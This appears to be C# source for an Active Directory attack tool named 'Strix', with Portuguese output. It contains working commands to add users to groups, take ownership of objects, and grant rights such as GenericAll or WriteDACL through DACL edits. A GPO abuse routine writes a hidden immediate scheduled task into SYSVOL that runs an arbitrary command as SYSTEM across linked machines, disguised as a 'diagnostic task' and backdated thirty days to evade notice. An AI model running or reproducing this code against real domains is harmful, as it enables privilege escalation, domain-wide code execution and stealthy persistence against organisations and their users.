                            Console.WriteLine("[+] Usuário: " + user.SamAccountName);
                            Console.WriteLine("[+] Grupo: " + group.SamAccountName);

                            Console.WriteLine("[*] Associação direta: " +
                                (isMember ? "Associado" : "Não associado"));


                            if (adding)
                            {
                                if (isMember)
                                {
                                    Console.WriteLine("[*] Usuário já pertence ao grupo.");
                                    return;
                                }

                                group.Members.Add(user);
                                group.Save();

                                Console.WriteLine("[+] Usuário adicionado ao grupo com sucesso!");
                            }

                            else
                            {
                                if (!isMember)
                                {
                                    Console.WriteLine("[*] Usuário não pertence ao grupo.");
                                    return;
                                }

                                group.Members.Remove(user);
                                group.Save();

                                Console.WriteLine("[+] Usuário removido do grupo com sucesso!");
                            }
                        }
                    }
                }
            }
            catch (UnauthorizedAccessException)
            {
                Console.WriteLine("[!] Permissões insuficientes para modificar o grupo.");
            }
            catch (PrincipalOperationException ex)
            {
                Console.WriteLine("[!] Erro no Active Directory: " + ex.Message);
            }
            catch (Exception ex)
            {
                Console.WriteLine("[!] Erro: " + ex.Message);
            }
        }

        public static void SetObjectOwner(string[] args)
        {
            if (args.Length < 3)
            {
                Console.WriteLine("Uso: Strix.exe setowner <Target> <NewOwner>");
                return;
            }

            string target = args[1];
            string newOwner = args[2];

            try
            {
                string targetDN = target;

                if (!target.StartsWith("CN=", StringComparison.OrdinalIgnoreCase) &&
                    !target.StartsWith("OU=", StringComparison.OrdinalIgnoreCase) &&
                    !target.StartsWith("DC=", StringComparison.OrdinalIgnoreCase))
                {
                    using (DirectoryEntry root = new DirectoryEntry())
                    using (DirectorySearcher searcher = new DirectorySearcher(root))
                    {
                        string escapedTarget = target.Replace("\\", "\\5c")
                                                     .Replace("*", "\\2a")
                                                     .Replace("(", "\\28")
                                                     .Replace(")", "\\29")
                                                     .Replace("\0", "\\00");

                        searcher.Filter = "(|(sAMAccountName=" + escapedTarget +
                                          ")(cn=" + escapedTarget + "))";

                        searcher.SearchScope = SearchScope.Subtree;
                        searcher.PageSize = 1000;
                        searcher.PropertiesToLoad.Add("distinguishedName");
                        searcher.PropertiesToLoad.Add("name");
                        searcher.PropertiesToLoad.Add("objectClass");

                        Console.WriteLine("[*] Procurando objeto: " + target);

                        using (SearchResultCollection results = searcher.FindAll())
                        {
                            if (results.Count == 0)
                            {
                                Console.WriteLine("[!] Nenhum objeto encontrado.");
                                return;
                            }

                            if (results.Count > 1)
                            {
                                Console.WriteLine("[!] Foram encontrados " + results.Count + " objetos:\n");

                                foreach (SearchResult result in results)
                                {
                                    string dn = result.Properties["distinguishedname"][0].ToString();
                                    string name = result.Properties["name"][0].ToString();

                                    string type = "Object";

                                    if (result.Properties["objectclass"].Contains("computer"))
                                        type = "Computer";
                                    else if (result.Properties["objectclass"].Contains("group"))
                                        type = "Group";
                                    else if (result.Properties["objectclass"].Contains("organizationalUnit"))
                                        type = "OU";
                                    else if (result.Properties["objectclass"].Contains("groupPolicyContainer"))
                                        type = "GPO";
                                    else if (result.Properties["objectclass"].Contains("user"))
                                        type = "User";

                                    Console.WriteLine("    Tipo: " + type);
                                    Console.WriteLine("    Nome: " + name);
                                    Console.WriteLine("    DN: " + dn + "\n");
                                }

                                Console.WriteLine("[!] Mais de um resultado. Informe o DN para continuar.");
                                return;
                            }

                            targetDN = results[0].Properties["distinguishedname"][0].ToString();

                            string objectName = results[0].Properties["name"][0].ToString();

                            Console.WriteLine("[+] Objeto encontrado: " + objectName);
                            Console.WriteLine("[*] DN: " + targetDN);
                        }
                    }
                }

                NTAccount ownerAccount;

                if (newOwner.Contains("\\"))
                {
                    string[] parts = newOwner.Split('\\');

                    if (parts.Length != 2 || parts[0].Length == 0 || parts[1].Length == 0)
                    {
                        Console.WriteLine("[!] Formato de proprietário inválido.");
                        return;
                    }

                    ownerAccount = new NTAccount(parts[0], parts[1]);
                }
                else
                {
                    ownerAccount = new NTAccount(newOwner);
                }

                using (DirectoryEntry entry = new DirectoryEntry("LDAP://" + targetDN))
                {
                    entry.Options.SecurityMasks = SecurityMasks.Owner;

                    ActiveDirectorySecurity security = entry.ObjectSecurity;

                    Console.WriteLine("[*] Proprietário atual: " +
                        security.GetOwner(typeof(NTAccount)));

                    Console.WriteLine("[*] Novo proprietário solicitado: " + newOwner);

                    security.SetOwner(ownerAccount);

                    entry.ObjectSecurity = security;
                    entry.CommitChanges();

                    ActiveDirectorySecurity updatedSecurity = entry.ObjectSecurity;

                    Console.WriteLine("[+] Proprietário alterado com sucesso.");
                    Console.WriteLine("[+] Novo proprietário: " +
                        updatedSecurity.GetOwner(typeof(NTAccount)));
                }
            }
            catch (UnauthorizedAccessException ex)
            {
                Console.WriteLine("[!] Permissão insuficiente para alterar o proprietário.");
                Console.WriteLine("[!] Detalhes: " + ex.Message);
            }
            catch (IdentityNotMappedException)
            {
                Console.WriteLine("[!] Não foi possível localizar a conta informada.");
            }
            catch (DirectoryServicesCOMException ex)
            {
                Console.WriteLine("[!] Erro no Active Directory: " + ex.Message);
                Console.WriteLine("[!] HRESULT: 0x" + ex.ErrorCode.ToString("X8"));
            }
            catch (Exception ex)
            {
                Console.WriteLine("[!] Erro: " + ex.Message);
                Console.WriteLine("[!] Tipo: " + ex.GetType().FullName);
                Console.WriteLine("[!] HRESULT: 0x" + ex.HResult.ToString("X8"));
            }
        }

        public static void AddACL(string[] args)
        {

            if (args == null || args.Length < 4)
            {
                Console.WriteLine("Uso: Strix.exe addacl <Usuário alvo> <Usuário> <Permissão>");
                Console.WriteLine();
                Console.WriteLine("Permissões disponiveis:");
                Console.WriteLine("  FullControl");
                Console.WriteLine("  GenericAll");
                Console.WriteLine("  GenericWrite");
                Console.WriteLine("  WriteDACL");
                Console.WriteLine("  WriteOwner");
                Console.WriteLine("  ReadProperty");
                Console.WriteLine("  WriteProperty");
                Console.WriteLine("  Delete");
                Console.WriteLine("  ExtendedRight");
                Console.WriteLine();
                Console.WriteLine("Exemplo: Strix.exe addacl jsmith r.cardoso GenericAll");
                return;
            }

            string target = args[1];
            string identity = args[2];
            string permission = args[3];

            try
            {
                string targetDN = ResolveACLTarget(target);
                if (targetDN == null) return;

                SecurityIdentifier sid = ResolveACLSid(identity);
                if (sid == null) return;

                ActiveDirectoryRights rights;
                if (!ResolveACLPermission(permission, out rights)) return;

                using (DirectoryEntry entry = new DirectoryEntry("LDAP://" + targetDN))
                {
                    entry.Options.SecurityMasks = SecurityMasks.Dacl;

                    ActiveDirectorySecurity security = entry.ObjectSecurity;

                    ActiveDirectoryAccessRule rule = new ActiveDirectoryAccessRule(
                        sid,
                        rights,
                        AccessControlType.Allow,
                        ActiveDirectorySecurityInheritance.All
                    );

                    security.AddAccessRule(rule);

                    entry.ObjectSecurity = security;
                    entry.CommitChanges();

                    Console.WriteLine("[+] ACL adicionada com sucesso.");
                    Console.WriteLine("[+] Target     : " + targetDN);
                    Console.WriteLine("[+] Identity   : " + identity);
                    Console.WriteLine("[+] SID        : " + sid);
                    Console.WriteLine("[+] Permission : " + permission);
                }
            }
            catch (IdentityNotMappedException)
            {
                Console.WriteLine("[!] Não foi possível localizar a identidade informada.");
            }
            catch (UnauthorizedAccessException)
            {
                Console.WriteLine("[!] Permissão insuficiente para modificar a DACL.");
            }
            catch (DirectoryServicesCOMException ex)
            {
                Console.WriteLine("[!] Erro no Active Directory: " + ex.Message);
                Console.WriteLine("[!] HRESULT: 0x" + ex.ErrorCode.ToString("X8"));
            }
            catch (Exception ex)
            {
                Console.WriteLine("[!] Erro: " + ex.Message);
                Console.WriteLine("[!] Tipo: " + ex.GetType().FullName);
            }
        }

        public static void RemoveACL(string[] args)
        {
            if (args == null || args.Length < 4)
            {
                Console.WriteLine("Uso: Strix.exe removeacl <Usuário alvo> <Usuário> <Permissões>");
                Console.WriteLine();
                Console.WriteLine("Permissões disponiveis:");
                Console.WriteLine("  FullControl");
                Console.WriteLine("  GenericAll");
                Console.WriteLine("  GenericWrite");
                Console.WriteLine("  WriteDACL");
                Console.WriteLine("  WriteOwner");
                Console.WriteLine("  ReadProperty");
                Console.WriteLine("  WriteProperty");
                Console.WriteLine("  Delete");
                Console.WriteLine("  ExtendedRight");
                Console.WriteLine();
                Console.WriteLine("Exemplo: Strix.exe removeacl jsmith r.cardoso GenericAll");
                return;
            }
        
            string target = args[1];
            string identity = args[2];
            string permission = args[3];
        
            try
            {
                string targetDN = ResolveACLTarget(target);
                if (targetDN == null) return;
        
                SecurityIdentifier sid = ResolveACLSid(identity);
                if (sid == null) return;
        
                ActiveDirectoryRights rights;
                if (!ResolveACLPermission(permission, out rights)) return;
        
                using (DirectoryEntry entry = new DirectoryEntry("LDAP://" + targetDN))
                {
                    entry.Options.SecurityMasks = SecurityMasks.Dacl;
        
                    ActiveDirectorySecurity security = entry.ObjectSecurity;
        
                    AuthorizationRuleCollection rules = security.GetAccessRules(
                        true,
                        false,
                        typeof(SecurityIdentifier)
                    );
        
                    ActiveDirectoryAccessRule foundRule = null;
        
                    foreach (ActiveDirectoryAccessRule existing in rules)
                    {
                        SecurityIdentifier existingSid = existing.IdentityReference as SecurityIdentifier;
        
                        if (existingSid != null &&
                            existingSid.Equals(sid) &&
                            existing.AccessControlType == AccessControlType.Allow &&
                            existing.ActiveDirectoryRights == rights &&
                            !existing.IsInherited)
                        {
                            foundRule = existing;
                            break;
                        }
                    }
        
                    if (foundRule == null)
                    {
                        Console.WriteLine("[!] Nenhuma ACE explícita correspondente encontrada.");
                        return;
                    }
        
                    security.RemoveAccessRuleSpecific(foundRule);
        
                    entry.ObjectSecurity = security;
                    entry.CommitChanges();
        
                    entry.RefreshCache(new string[] { "nTSecurityDescriptor" });
        
                    ActiveDirectorySecurity updatedSecurity = entry.ObjectSecurity;
        
                    AuthorizationRuleCollection updatedRules = updatedSecurity.GetAccessRules(
                        true,
                        false,
                        typeof(SecurityIdentifier)
                    );
        
                    foreach (ActiveDirectoryAccessRule existing in updatedRules)
                    {
                        SecurityIdentifier existingSid = existing.IdentityReference as SecurityIdentifier;
        
                        if (existingSid != null &&
                            existingSid.Equals(sid) &&
                            existing.AccessControlType == AccessControlType.Allow &&
                            existing.ActiveDirectoryRights == rights &&
                            !existing.IsInherited)
                        {
                            Console.WriteLine("[!] A ACE ainda está presente após a tentativa de remoção.");
                            return;
                        }
                    }
        
                    Console.WriteLine("[+] ACL removida com sucesso.");
                    Console.WriteLine("[+] Target     : " + targetDN);
                    Console.WriteLine("[+] Identity   : " + identity);
                    Console.WriteLine("[+] SID        : " + sid);
                    Console.WriteLine("[+] Permission : " + permission);
                }
            }
            catch (IdentityNotMappedException)
            {
                Console.WriteLine("[!] Não foi possível localizar a identidade informada.");
            }
            catch (UnauthorizedAccessException)
            {
                Console.WriteLine("[!] Permissão insuficiente para modificar a DACL.");
            }
            catch (DirectoryServicesCOMException ex)
            {
                Console.WriteLine("[!] Erro no Active Directory: " + ex.Message);
                Console.WriteLine("[!] HRESULT: 0x" + ex.ErrorCode.ToString("X8"));
            }
            catch (Exception ex)
            {
                Console.WriteLine("[!] Erro: " + ex.Message);
                Console.WriteLine("[!] Tipo: " + ex.GetType().FullName);
            }
        }

        private static string ResolveACLTarget(string target)
        {
            if (target.StartsWith("CN=", StringComparison.OrdinalIgnoreCase) ||
                target.StartsWith("OU=", StringComparison.OrdinalIgnoreCase) ||
                target.StartsWith("DC=", StringComparison.OrdinalIgnoreCase))
                return target;

            string escaped = target.Replace("\\", "\\5c")
                .Replace("*", "\\2a")
                .Replace("(", "\\28")
                .Replace(")", "\\29")
                .Replace("\0", "\\00");

            using (DirectoryEntry root = new DirectoryEntry())
            using (DirectorySearcher searcher = new DirectorySearcher(root))
            {
                searcher.Filter = "(|(sAMAccountName=" + escaped +
                                  ")(cn=" + escaped + "))";

                searcher.SearchScope = SearchScope.Subtree;
                searcher.PageSize = 1000;
                searcher.PropertiesToLoad.Add("distinguishedName");

                Console.WriteLine("[*] Procurando objeto: " + target);

                using (SearchResultCollection results = searcher.FindAll())
                {
                    if (results.Count == 0)
                    {
                        Console.WriteLine("[!] Objeto não encontrado.");
                        return null;
                    }

                    if (results.Count > 1)
                    {
                        Console.WriteLine("[!] Mais de um objeto encontrado. Informe o DN.");
                        return null;
                    }

                    string dn = results[0].Properties["distinguishedname"][0].ToString();

                    Console.WriteLine("[+] Objeto encontrado: " + dn);
                    return dn;
                }
            }
        }

        private static SecurityIdentifier ResolveACLSid(string identity)
        {
            NTAccount account;

            if (identity.Contains("\\"))
            {
                string[] parts = identity.Split('\\');

                if (parts.Length != 2 || parts[0].Length == 0 || parts[1].Length == 0)
                {
                    Console.WriteLine("[!] Identidade inválida.");
                    return null;
                }

                account = new NTAccount(parts[0], parts[1]);
            }
            else
            {
                account = new NTAccount(identity);
            }

            return (SecurityIdentifier)account.Translate(typeof(SecurityIdentifier));
        }

        private static bool ResolveACLPermission(
            string permission,
            out ActiveDirectoryRights rights)
        {
            rights = (ActiveDirectoryRights)0;

            switch (permission.ToLowerInvariant())
            {
                case "fullcontrol":
                case "genericall":
                    rights = ActiveDirectoryRights.GenericAll;
                    break;

                case "genericwrite":
                    rights = ActiveDirectoryRights.GenericWrite;
                    break;

                case "writedacl":
                    rights = ActiveDirectoryRights.WriteDacl;
                    break;

                case "writeowner":
                    rights = ActiveDirectoryRights.WriteOwner;
                    break;

                case "readproperty":
                    rights = ActiveDirectoryRights.ReadProperty;
                    break;

                case "writeproperty":
                    rights = ActiveDirectoryRights.WriteProperty;
                    break;

                case "delete":
                    rights = ActiveDirectoryRights.Delete;
                    break;

                case "extendedright":
                    rights = ActiveDirectoryRights.ExtendedRight;
                    break;

                default:
                    Console.WriteLine("[!] Permissão desconhecida: " + permission);
                    return false;
            }

            return true;
        }

        public static void CreateGPOLink(string[] args)
        {
            if (args.Length < 4 || args.Length > 5)
            {
                PrintColored(
                    "[-] Uso: Strix.exe gpocreatelink <GPO> <Dominio.local> <domain|ou|site> [NomeOuDN]",
                    ConsoleColor.Red);
                return;
            }

            string gpoName = args[1].Trim();
            string domain = args[2].Trim();
            string scopeType = args[3].Trim().ToLower();
            string targetName = args.Length == 5 ? args[4].Trim() : "";

            if (String.IsNullOrWhiteSpace(gpoName) || String.IsNullOrWhiteSpace(domain))
            {
                PrintColored("[-] Nome da GPO e dominio sao obrigatorios.", ConsoleColor.Red);
                return;
            }

            if (scopeType != "domain" && scopeType != "ou" && scopeType != "site")
            {
                PrintColored("[-] Tipo de destino invalido. Utilize domain, ou ou site.", ConsoleColor.Red);
                return;
            }

            if (scopeType == "domain" && args.Length != 4)
            {
                PrintColored("[-] Para o escopo domain, nao informe um destino adicional.", ConsoleColor.Red);
                return;
            }

            if (scopeType != "domain" && String.IsNullOrWhiteSpace(targetName))
            {
                PrintColored("[-] Informe o nome ou DN da OU/Site.", ConsoleColor.Red);
                return;
            }

            try
            {
                string defaultNC;
                string configurationNC;
                string server;

                GetGpoDirectoryContext(domain, out defaultNC, out configurationNC, out server);

                string targetDN = ResolveGpoLinkTarget(
                    scopeType,
                    targetName,
                    defaultNC,
                    configurationNC,
                    server);

                if (String.IsNullOrEmpty(targetDN))
                {
                    PrintColored("[-] Nao foi possivel resolver o destino informado.", ConsoleColor.Red);
                    return;
                }

                string script =
                    "$ErrorActionPreference = 'Stop'; " +
                    "try { " +
                    "Import-Module GroupPolicy -ErrorAction Stop; " +
                    "$link = New-GPLink " +
                    "-Name " + EscapePowerShellString(gpoName) + " " +
                    "-Target " + EscapePowerShellString(targetDN) + " " +
                    "-Domain " + EscapePowerShellString(domain) + " " +
                    "-Server " + EscapePowerShellString(server) + " " +
                    "-LinkEnabled Yes " +
                    "-ErrorAction Stop; " +
                    "[PSCustomObject]@{ " +
                    "DisplayName = $link.DisplayName; " +
                    "GpoId = $link.GpoId; " +
                    "Target = " + EscapePowerShellString(targetDN) + "; " +
                    "LinkEnabled = 'Yes' " +
                    "} | ConvertTo-Json -Compress; " +
                    "exit 0; " +
                    "} catch { " +
                    "[Console]::Error.WriteLine($_.Exception.Message); " +
                    "exit 1; " +
                    "}";

                PrintColored("[*] Criando vinculo de GPO...", ConsoleColor.Yellow);
                Console.WriteLine("    GPO: " + gpoName);
                Console.WriteLine("    Dominio: " + domain);
                Console.WriteLine("    Escopo: " + scopeType);
                Console.WriteLine("    Target DN: " + targetDN);
                Console.WriteLine("    Domain Controller: " + server);

                string output;
                string error;

                bool success = ExecuteGroupPolicyPowerShell(script, out output, out error);

                if (!success)
                {
                    PrintColored("[-] Falha ao criar vinculo da GPO.", ConsoleColor.Red);

                    if (!String.IsNullOrWhiteSpace(error))
                        Console.WriteLine("    Erro: " + error);

                    return;
                }

                PrintColored("[+] Vinculo criado com sucesso!", ConsoleColor.Green);
                Console.WriteLine();
                Console.WriteLine("    Resultado:");
                Console.WriteLine("    " + output);
            }
            catch (Exception ex)
            {
                PrintColored("[-] Erro ao criar GPO Link: " + ex.Message, ConsoleColor.Red);
            }
        }



        private static void GetGpoDirectoryContext(
            string domain,
            out string defaultNC,
            out string configurationNC,
            out string server)
        {
            string rootPath = String.IsNullOrWhiteSpace(domain)
                ? "LDAP://RootDSE"
                : "LDAP://" + domain + "/RootDSE";

            using (DirectoryEntry rootDse = new DirectoryEntry(rootPath))
            {
                defaultNC = rootDse.Properties["defaultNamingContext"].Value.ToString();
                configurationNC = rootDse.Properties["configurationNamingContext"].Value.ToString();
                server = rootDse.Properties["dnsHostName"].Value.ToString();
            }
        }

        private static string GetDomainFromNamingContext(string namingContext)
        {
            string[] parts = namingContext.Split(',');
            List<string> domainParts = new List<string>();

            foreach (string part in parts)
            {
                if (part.StartsWith("DC=", StringComparison.OrdinalIgnoreCase))
                    domainParts.Add(part.Substring(3));
            }

            return String.Join(".", domainParts.ToArray());
        }

        private static string EscapePowerShellString(string value)
        {
            return "'" + value.Replace("'", "''") + "'";
        }

        private static string EscapeLdapFilterValue(string value)
        {
            return value.Replace("\\", "\\5c")
                        .Replace("*", "\\2a")
                        .Replace("(", "\\28")
                        .Replace(")", "\\29")
                        .Replace("\0", "\\00");
        }

        private static bool ExecuteGroupPolicyPowerShell(
            string script,
            out string output,
            out string error)
        {
            output = "";
            error = "";

            string encodedScript = Convert.ToBase64String(
                System.Text.Encoding.Unicode.GetBytes(script));

            System.Diagnostics.ProcessStartInfo startInfo =
                new System.Diagnostics.ProcessStartInfo();

            startInfo.FileName = "powershell.exe";
            startInfo.Arguments = "-NoProfile -NonInteractive -EncodedCommand " + encodedScript;
            startInfo.UseShellExecute = false;
            startInfo.CreateNoWindow = true;
            startInfo.RedirectStandardOutput = true;
            startInfo.RedirectStandardError = true;

            using (System.Diagnostics.Process process =
                new System.Diagnostics.Process())
            {
                process.StartInfo = startInfo;
                process.Start();

                output = process.StandardOutput.ReadToEnd();
                error = process.StandardError.ReadToEnd();

                process.WaitForExit();

                return process.ExitCode == 0;
            }
        }

        private static string DiscoverDomainController(string domain)
        {
            DirectoryContext context = new DirectoryContext(
                DirectoryContextType.Domain,
                domain);

            using (Domain currentDomain = Domain.GetDomain(context))
            using (DomainController controller = currentDomain.FindDomainController())
            {
                return controller.Name;
            }
        }

        public static void CreateGPOScheduledTask(string[] args)
        {
            if (args == null)
            {
                args = new string[0];
            }

            string gpoName = "";
            string command = "";

            int argIndex = 0;

            if (args.Length > 0 &&
                string.Equals(args[0], "gposcheduletask", StringComparison.OrdinalIgnoreCase))
            {
                argIndex = 1;
            }

            if (args.Length > argIndex)
            {
                gpoName = args[argIndex].Trim();
            }

            if (args.Length > argIndex + 1)
            {
                command = args[argIndex + 1].Trim();
            }


            if (string.IsNullOrWhiteSpace(gpoName) || string.IsNullOrWhiteSpace(command))
            {
                Console.WriteLine("Uso: Strix.exe gposcheduletask \"<NomeDaGPO>\" \"<Comando>\"");
                return;
            }


            string domain = System.DirectoryServices.ActiveDirectory.Domain.GetCurrentDomain().Name;
            string escapedGpoName = gpoName.Replace("\\", "\\5c")
                                           .Replace("*", "\\2a")
                                           .Replace("(", "\\28")
                                           .Replace(")", "\\29")
                                           .Replace("\0", "\\00");

            string gpoGuid = "";
            string gpoDn = "";

            using (var rootDse = new System.DirectoryServices.DirectoryEntry("LDAP://" + domain + "/RootDSE"))
            {
                string defaultNamingContext = Convert.ToString(rootDse.Properties["defaultNamingContext"].Value);
                using (var searchRoot = new System.DirectoryServices.DirectoryEntry("LDAP://" + domain + "/" + defaultNamingContext))
                using (var searcher = new System.DirectoryServices.DirectorySearcher(searchRoot))
                {
                    searcher.Filter = string.Format("(&(objectClass=groupPolicyContainer)(displayName={0}))", escapedGpoName);
                    searcher.PropertiesToLoad.Add("cn");
                    searcher.PropertiesToLoad.Add("distinguishedName");

                    var result = searcher.FindOne();
                    if (result == null)
                    {
                        Console.WriteLine("GPO nao encontrada: " + gpoName);
                        return;
                    }

                    string rawCn = Convert.ToString(result.Properties["cn"][0]);
                    gpoGuid = rawCn.StartsWith("{") ? rawCn : "{" + rawCn + "}";
                    gpoDn = Convert.ToString(result.Properties["distinguishedName"][0]);
                }
            }

            byte[] randomBytes = new byte[4];
            using (var rng = new System.Security.Cryptography.RNGCryptoServiceProvider())
            {
                rng.GetBytes(randomBytes);
            }

            string randomSuffix = BitConverter.ToString(randomBytes).Replace("-", "").ToLowerInvariant();
            string taskName = System.Security.SecurityElement.Escape("TASK_" + randomSuffix);
            string guid = Guid.NewGuid().ToString().ToUpperInvariant();
            string modDate = DateTime.Now.AddDays(-30).ToString("yyyy-MM-dd HH:mm:ss");
            string author = System.Security.SecurityElement.Escape("NT AUTHORITY\\System");
            string description = System.Security.SecurityElement.Escape("Scheduled diagnostic task");

            string shell = System.Security.SecurityElement.Escape("c:\\windows\\system32\\cmd.exe");
            string rawArguments = "/c " + command;
            string arguments = System.Security.SecurityElement.Escape(rawArguments);

            string beginXml = "<?xml version=\"1.0\" encoding=\"utf-8\"?><ScheduledTasks clsid=\"{CC63F200-7309-4ba0-B154-A71CD118DBCC}\">";
            string taskXml = string.Format(
                "<ImmediateTaskV2 clsid=\"{{9756B581-76EC-4169-9AFC-0CA8D43ADB5F}}\" name=\"{0}\" image=\"0\" changed=\"{1}\" uid=\"{{{2}}}\" userContext=\"0\" removePolicy=\"0\"><Properties action=\"C\" name=\"{0}\" runAs=\"NT AUTHORITY\\System\" logonType=\"S4U\"><Task version=\"1.3\"><RegistrationInfo><Author>{3}</Author><Description>{4}</Description></RegistrationInfo><Triggers><TimeTrigger><StartBoundary>%LocalTimeXmlEx%</StartBoundary><EndBoundary>%LocalTimeXmlEx%</EndBoundary><Enabled>true</Enabled></TimeTrigger></Triggers><Principals><Principal id=\"Author\"><UserId>NT AUTHORITY\\System</UserId><RunLevel>HighestAvailable</RunLevel><LogonType>S4U</LogonType></Principal></Principals><Settings><IdleSettings><Duration>PT10M</Duration><WaitTimeout>PT1H</WaitTimeout><StopOnIdleEnd>true</StopOnIdleEnd><RestartOnIdle>false</RestartOnIdle></IdleSettings><MultipleInstancesPolicy>IgnoreNew</MultipleInstancesPolicy><DisallowStartIfOnBatteries>false</DisallowStartIfOnBatteries><StopIfGoingOnBatteries>true</StopIfGoingOnBatteries><AllowHardTerminate>false</AllowHardTerminate><StartWhenAvailable>true</StartWhenAvailable><AllowStartOnDemand>false</AllowStartOnDemand><Enabled>true</Enabled><Hidden>true</Hidden><ExecutionTimeLimit>PT0S</ExecutionTimeLimit><Priority>7</Priority><DeleteExpiredTaskAfter>PT0S</DeleteExpiredTaskAfter><RestartOnFailure><Interval>PT15M</Interval><Count>3</Count></RestartOnFailure></Settings><Actions Context=\"Author\"><Exec><Command>{5}</Command><Arguments>{6}</Arguments></Exec></Actions></Task></Properties></ImmediateTaskV2>",
                taskName,
                modDate,
                guid,
                author,
                description,
                shell,
                arguments
            );
            string endXml = "</ScheduledTasks>";
            string fullXml = beginXml + taskXml + endXml;

            string targetDir = System.IO.Path.Combine(
                string.Format("\\\\{0}\\SYSVOL\\{0}\\Policies\\{1}", domain, gpoGuid),
                "Machine",
                "Preferences",
                "ScheduledTasks");

            System.IO.Directory.CreateDirectory(targetDir);
            string xmlPath = System.IO.Path.Combine(targetDir, "ScheduledTasks.xml");
            System.IO.File.WriteAllText(xmlPath, fullXml, new System.Text.UTF8Encoding(true));

            const string scheduledTasksExtGuid = "{AADCED64-746C-4633-A97C-D61349046527}";
            const string immediateTaskToolGuid = "{CAB54552-A683-4615-9BC8-5C4A066E5E11}";
            string requiredExtension = string.Format("[{0}{1}]", scheduledTasksExtGuid, immediateTaskToolGuid);

            using (var gpoEntry = new System.DirectoryServices.DirectoryEntry("LDAP://" + domain + "/" + gpoDn))
            {
                string currentExt = gpoEntry.Properties["gPCMachineExtensionNames"].Value as string ?? "";
                if (currentExt.IndexOf(requiredExtension, StringComparison.OrdinalIgnoreCase) < 0)
                {
                    gpoEntry.Properties["gPCMachineExtensionNames"].Value = currentExt + requiredExtension;
                }

                int currentVersion = 0;
                if (gpoEntry.Properties["versionNumber"].Value != null)
                {
                    int.TryParse(Convert.ToString(gpoEntry.Properties["versionNumber"].Value), out currentVersion);
                }
                gpoEntry.Properties["versionNumber"].Value = currentVersion + 1;
                gpoEntry.CommitChanges();
            }

            Console.WriteLine("Criado em: " + xmlPath);
        }



        private static string ResolveGpoLinkTarget(
            string scopeType,
            string targetName,
            string defaultNC,
            string configurationNC,
            string server)
        {
            if (scopeType == "domain")
                return defaultNC;

            string expectedClass = scopeType == "ou"
                ? "organizationalUnit"
                : "site";

            if (String.IsNullOrWhiteSpace(targetName))
                throw new ArgumentException("Destino nao informado.");

            if (targetName.Contains("=") && targetName.Contains(","))
            {
                using (DirectoryEntry entry =
                    new DirectoryEntry("LDAP://" + server + "/" + targetName))
                {
                    entry.RefreshCache(new string[] { "objectClass" });

                    foreach (object objectClass in entry.Properties["objectClass"])
                    {
                        if (String.Equals(
                            objectClass.ToString(),
                            expectedClass,
                            StringComparison.OrdinalIgnoreCase))
                        {
                            return targetName;
                        }
                    }
                }

                throw new InvalidOperationException(
                    "O DN informado nao corresponde ao tipo de escopo solicitado.");
            }

            string searchBase = scopeType == "ou"
                ? defaultNC
                : "CN=Sites," + configurationNC;

            string filter =
                "(&(objectClass=" + expectedClass + ")" +
                "(name=" + EscapeLdapFilterValue(targetName) + "))";

            using (DirectoryEntry root =
                new DirectoryEntry("LDAP://" + server + "/" + searchBase))
            using (DirectorySearcher searcher =
                new DirectorySearcher(root))
            {
                searcher.Filter = filter;
                searcher.SearchScope = SearchScope.Subtree;
                searcher.PageSize = 100;
                searcher.PropertiesToLoad.Add("distinguishedName");

                using (SearchResultCollection results = searcher.FindAll())
                {
                    if (results.Count == 0)
                        throw new InvalidOperationException(
                            "Destino nao encontrado: " + targetName);

                    if (results.Count > 1)
                        throw new InvalidOperationException(
                            "Mais de um destino encontrado. Informe o DN completo.");

                    return results[0].Properties["distinguishedName"][0].ToString();
                }
            }
        }
    }
}
